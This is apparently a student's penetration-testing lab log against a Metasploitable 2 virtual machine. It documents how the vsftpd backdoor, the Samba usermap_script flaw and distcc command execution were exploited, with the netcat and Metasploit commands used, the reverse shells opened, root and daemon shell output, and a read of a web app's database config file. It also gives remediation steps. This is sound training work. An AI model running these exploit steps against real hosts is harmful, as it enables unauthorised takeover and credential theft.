# Network VAPT Project

**Date:** 27 December 2026

## Project Overview

I will perform a network-based Vulnerability Assessment and Penetration Testing (VAPT) exercise and prepare a detailed report.

### Lab Setup

- **Attacker Machine:** Kali Linux
- **Target Machine:** Metasploitable 2 (running in VirtualBox)

### IP Address Details

| Machine | IP Address |
|---|---|
| Kali Linux (Attacker) | `192.168.1.10` (may change depending on the network connection) |
| Metasploitable 2 (Target) | `192.168.56.101` |

**Note:** These IP addresses belong to different networks.

## Project Plan

I will first perform the assessment manually to understand the process. After completing the manual assessment, I will develop a Python automation script to automate selected tasks.

**Planned Duration:** 1 Week

## Task 1 – 28 December 2026

**Objective:** Identify and manually validate a known FTP vulnerability on the target machine.

### 1. Service Discovery

First, I scanned the target machine to identify running services and their versions.

**Command:**
```bash
nmap -sV -p 21 <target-ip>
```

**Findings:**

| Detail | Result |
|---|---|
| Service | FTP |
| Port | 21/tcp |
| Service version | vsftpd 2.3.4 |
| Port status | Open |

After identifying the FTP service and version, I researched known vulnerabilities associated with vsftpd 2.3.4.

### 2. Vulnerability Research

I identified a known backdoor vulnerability:

- **CVE:** CVE-2011-2523
- **Affected software:** Trojaned vsftpd 2.3.4 distribution
- **Vulnerability type:** Unauthenticated Remote Command Execution (RCE)
- **Impact:** An attacker can obtain remote command execution with root privileges.

### 3. Automated Vulnerability Detection

I used an Nmap NSE script to check whether the target was affected by the known backdoor.

**Command:**
```bash
nmap --script ftp-vsftpd-backdoor -p 21 192.168.56.101
```

**Result:**

- Port 21/tcp: Open
- Service: FTP
- Detected version: vsftpd 2.3.4
- Nmap vulnerability status: VULNERABLE
- CVE: CVE-2011-2523
- Exploit result: `uid=0(root) gid=0(root)`

The Nmap result indicated that the target was vulnerable and that the backdoor could provide root-level command execution.

### 4. Manual Vulnerability Validation

I did not want to depend only on automated scanning. I wanted to understand and manually validate how the vulnerability worked.

I connected to the FTP service and entered a username ending with the special characters `:)`.

This triggered the existing backdoor in the compromised vsftpd software.

I then used Netcat to connect to the backdoor listener on TCP port 6200.

**Connection command:**
```bash
nc -vn 192.168.56.101 6200
```

After establishing the connection, I obtained a shell on the target machine.

To improve shell interaction, I used:

```bash
python -c "import pty; pty.spawn('/bin/bash')"
```

### 5. Evidence and Validation

I verified that the shell was running on the Metasploitable target machine.

I executed the following command:

```bash
id
```

**Output:**
```text
uid=0(root) gid=0(root)
```

This confirmed that I had obtained root-level access to the target machine without providing valid FTP credentials.

### 6. Security Impact

The vulnerability allows an unauthenticated remote attacker to trigger the hidden backdoor and execute commands on the affected machine.

Potential impact includes:

- Unauthorised remote access.
- Root-level privileges.
- Complete compromise of the affected machine.
- Potential access to sensitive files and system resources.

### 7. Remediation

- Remove the compromised vsftpd installation.
- Install software from a trusted and verified source.
- Verify software integrity using cryptographic signatures and checksums.
- Update to a trusted, supported version.
- Restrict FTP access to authorised systems.
- Monitor unexpected listening ports and suspicious processes.

### 8. Learning Outcomes

During this task, I learned:

1. How to identify FTP services and their versions using Nmap.
2. How to research known vulnerabilities using CVE references.
3. How Nmap NSE scripts help detect known vulnerabilities.
4. How the vsftpd 2.3.4 backdoor is triggered.
5. How Netcat can establish a connection to a listening TCP port.
6. How to distinguish automated vulnerability detection from manual validation.
7. How a software supply-chain compromise can introduce malicious code into legitimate software.

### 9. Task Status

**Goal:** Complete the first manual vulnerability assessment and document the results.

**Status:** Completed.

**Key achievement:** Successfully identified and manually validated CVE-2011-2523 in the isolated Metasploitable lab and confirmed root-level access.

---

*Note: The backdoor was already present in the compromised vsftpd distribution. My testing triggered and validated the existing backdoor; I did not create it.*


## Task 2 – 29 December 2026

**Objective:** Identify and manually assess an SMB vulnerability.

1. Identify SMB services running on the target.
2. Identify SMB ports (139 and 445).
3. Find the SMB service version.
4. Research known vulnerabilities (CVEs) for the identified version.
5. Manually validate one vulnerability in the isolated lab.
6. Collect evidence and document the findings.

### 1. Service Discovery

First, I scanned the target machine to identify running services and their versions.

**Command:**

```bash
nmap -sV -p 139,445 <target-ip>
```

**Findings:**

```text
PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)

MAC Address: 08:00:27:5D:B1:DA (Oracle VirtualBox virtual NIC)
```

After identifying the SMB service, I noticed that the same service was available on two ports: 139 and 445.

The version displayed by Nmap was a range (3.X to 4.X), so I needed to identify the exact Samba version running on the target.

I used the following Nmap script:

```bash
nmap --script smb-os-discovery -p 139 <target-ip>
```

**Result:**

```text
Host script results:
| smb-os-discovery:
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: metasploitable
|   Domain name: localdomain
|   FQDN: metasploitable.localdomain
```

Now I identified the Samba version as 3.0.20-Debian.

### 2. Vulnerability Research

After identifying the Samba version, I researched known vulnerabilities associated with it.

I found the following CVE:

- **CVE:** CVE-2007-2447
- **Affected software:** Samba 3.0.20
- **Vulnerability type:** Unauthenticated Remote Command Execution (RCE)
- **Impact:** An attacker may execute commands remotely on the vulnerable server without valid authentication.

### 3. Manual Vulnerability Validation

I decided to validate the identified vulnerability using the Metasploit Framework.

First, I selected the Samba usermap_script exploit.

```text
msf > use exploit/multi/samba/usermap_script
```

I configured the target IP and port.

Initially, I entered the wrong target IP (`192.162.56.101` instead of `192.168.56.101`).

I also tried port 139 and port 445, but the exploit did not create a session.

**Initial result:**

```text
Exploit failed [unreachable]: Rex::ConnectionRefused
Exploit completed, but no session was created.
```

After correcting the target IP, I still did not receive a session.

Then I checked my Kali network configuration using:

```bash
ip route
```

I discovered that my Kali machine had two network interfaces:

- `wlan0`: 192.168.1.10 (Wi-Fi)
- `vboxnet0`: 192.168.56.1 (VirtualBox network)

I was using my Wi-Fi IP as LHOST. I changed it to the VirtualBox network IP.

**Correct LHOST:** 192.168.56.1

After changing the LHOST, I executed the exploit again.

**Result:**

```text
[*] Started reverse TCP double handler on 192.168.56.1:4444
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command shell session 1 opened
(192.168.56.1:4444 -> 192.168.56.101:44847)
```

This time, Metasploit successfully created a command shell session.

### 4. Manual Verification

After obtaining the shell, I explored the target machine.

I navigated to the `/home/msfadmin` directory and created a test folder named `test_smb`.

I then executed the `id` command to check the current user privileges.

**Command:**

```bash
id
```

**Output:**

```text
uid=0(root) gid=0(root)
```

This confirmed that I had obtained root-level access to the target machine without providing valid SMB credentials.

### 5. Security Impact

The vulnerability allows an unauthenticated remote attacker to execute commands on the affected machine.

Potential impacts include:

- Unauthorised remote access.
- Remote command execution.
- Root-level privileges.
- Complete compromise of the target machine.
- Potential access to sensitive files and system resources.

### 6. Learning Outcomes

During this task, I learned:

1. How to identify SMB services and their versions using Nmap.
2. How to identify SMB ports 139 and 445.
3. How to use Nmap scripts to discover operating system and Samba information.
4. How to research known vulnerabilities using CVE references.
5. How to use Metasploit to validate a known Samba vulnerability.
6. How LHOST and network interfaces affect reverse connections.
7. How to verify the privileges obtained after exploitation.

### 7. Task Status

**Goal:** Complete the SMB vulnerability assessment and document the results.

**Status:** Completed.

**Key achievement:** Successfully identified and manually validated CVE-2007-2447 in the isolated Metasploitable lab and confirmed root-level access.


## Task 3 – 30 December 2026

**Objective:** Identify and manually assess a DistCC vulnerability.

1. Identify whether port 3632 is open on the target.
2. Identify the DistCC service and version.
3. Research known vulnerabilities (CVEs) for the identified version.
4. Understand how the identified vulnerability works.
5. Manually validate one vulnerability in the isolated lab.
6. Collect evidence and document the findings.

### 1. Service Discovery

First, I scanned the target machine to identify running services and their versions.

**Command:**

```bash
nmap -sV -p 3632 <target-ip>
```

**Findings:**

```text
PORT     STATE SERVICE VERSION
3632/tcp open  distccd distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))

MAC Address: 08:00:27:5D:B1:DA (Oracle VirtualBox virtual NIC)
```

After identifying the DistCC service, I collected the service and version information reported by Nmap.

### 2. Vulnerability Research

After identifying the DistCC service, I researched known vulnerabilities associated with it.

I found the following CVE:

- **CVE:** CVE-2004-2687
- **Affected software:** DistCC service with vulnerable configuration
- **Vulnerability type:** Unauthenticated Remote Command Execution (RCE)
- **Impact:** An attacker may execute arbitrary commands remotely through the exposed DistCC service without valid authentication. The commands execute with the privileges of the DistCC daemon account.

### 3. Automated Vulnerability Validation

I used an Nmap script to check whether the target was vulnerable to the identified DistCC issue.

**Command:**

```bash
nmap -p 3632 192.168.56.101 --script distcc-cve2004-2687 --script-args="distcc-cve2004-2687.cmd='id'"
```

**Result:**

```text
PORT     STATE SERVICE
3632/tcp open  distccd

| distcc-cve2004-2687:
|   VULNERABLE:
|   distcc Daemon Command Execution
|     State: VULNERABLE (Exploitable)
|     IDs: CVE:CVE-2004-2687
|     Risk factor: High
|     CVSSv2: 9.3 (HIGH)
|
|     Allows executing of arbitrary commands on systems
|     running distccd 3.1 and earlier.
|
|     uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

The Nmap result indicated that the target allowed remote command execution through the DistCC service.

### 4. Manual Vulnerability Validation

I decided to manually validate the identified vulnerability using the Metasploit Framework.

First, I selected the DistCC exploit module.

```text
use exploit/unix/misc/distcc_exec
```

I configured the target IP, payload, and listening IP.

After configuring the required settings, I executed the exploit.

**Result:**

```text
[*] Started reverse TCP double handler on 192.168.56.1:4444
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command shell session 1 opened
(192.168.56.1:4444 -> 192.168.56.101:60214)
```

This time, Metasploit successfully created a command shell session.

### 5. Manual Verification

After obtaining the shell, I explored the target machine and checked the current user privileges.

**Command:**

```bash
id
```

**Output:**

```text
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

This confirmed that I had obtained remote command execution with the privileges of the daemon account.

I then attempted to access files on the target machine.

**Command:**

```bash
cat /var/www/dvwa/config/config.inc.php
```

**Result:**

I successfully accessed the DVWA database configuration file and identified the database settings, including the database name, username, and password field.

I also attempted to inspect a file in the current directory but received a permission denied error.

This demonstrated that the shell had limited privileges rather than root-level access.

### 6. Security Impact

The vulnerability allows an unauthenticated remote attacker to execute commands on a machine running a vulnerable DistCC service.

Potential impacts include:

- Unauthorised remote command execution.
- Access to files readable by the daemon account.
- Disclosure of application configuration files.
- Exposure of database connection information.
- Potential further compromise if additional local vulnerabilities or misconfigurations exist.

### 7. Learning Outcomes

During this task, I learned:

1. How to identify the DistCC service and port using Nmap.
2. How to research known vulnerabilities using CVE references.
3. How to use Nmap scripts to validate known vulnerabilities.
4. How to use Metasploit to test a DistCC vulnerability.
5. How to obtain a remote command shell through an exposed service.
6. How to verify the privileges of the obtained shell.
7. How to access application configuration files based on the current user permissions.
8. How remote command execution can expose sensitive application information without granting root access.

### 8. Task Status

**Goal:** Complete the DistCC vulnerability assessment and document the findings.

**Status:** Completed.

**Key achievement:** Successfully identified and manually validated the DistCC remote command execution vulnerability in the isolated Metasploitable lab and obtained a command shell with daemon-level privileges.

# Task 4 – 31 December 2026

**Objective:** Perform an Apache HTTP Server vulnerability assessment on the Metasploitable 2 target.

1. Identify the HTTP service running on port 80 and determine its version.
2. Enumerate the web server using Nmap and identify exposed information and HTTP methods.
3. Perform web directory and file discovery using Gobuster.
4. Research relevant CVEs and potential security misconfigurations based on the discovered service.
5. Manually validate one potential vulnerability in the isolated lab.
6. Collect evidence and document the findings, impact, and validation results.

**Target:** 192.168.56.101  
**Environment:** Metasploitable 2 – Isolated VirtualBox Lab

**Deliverable:** Vulnerability assessment report with findings and supporting evidence.

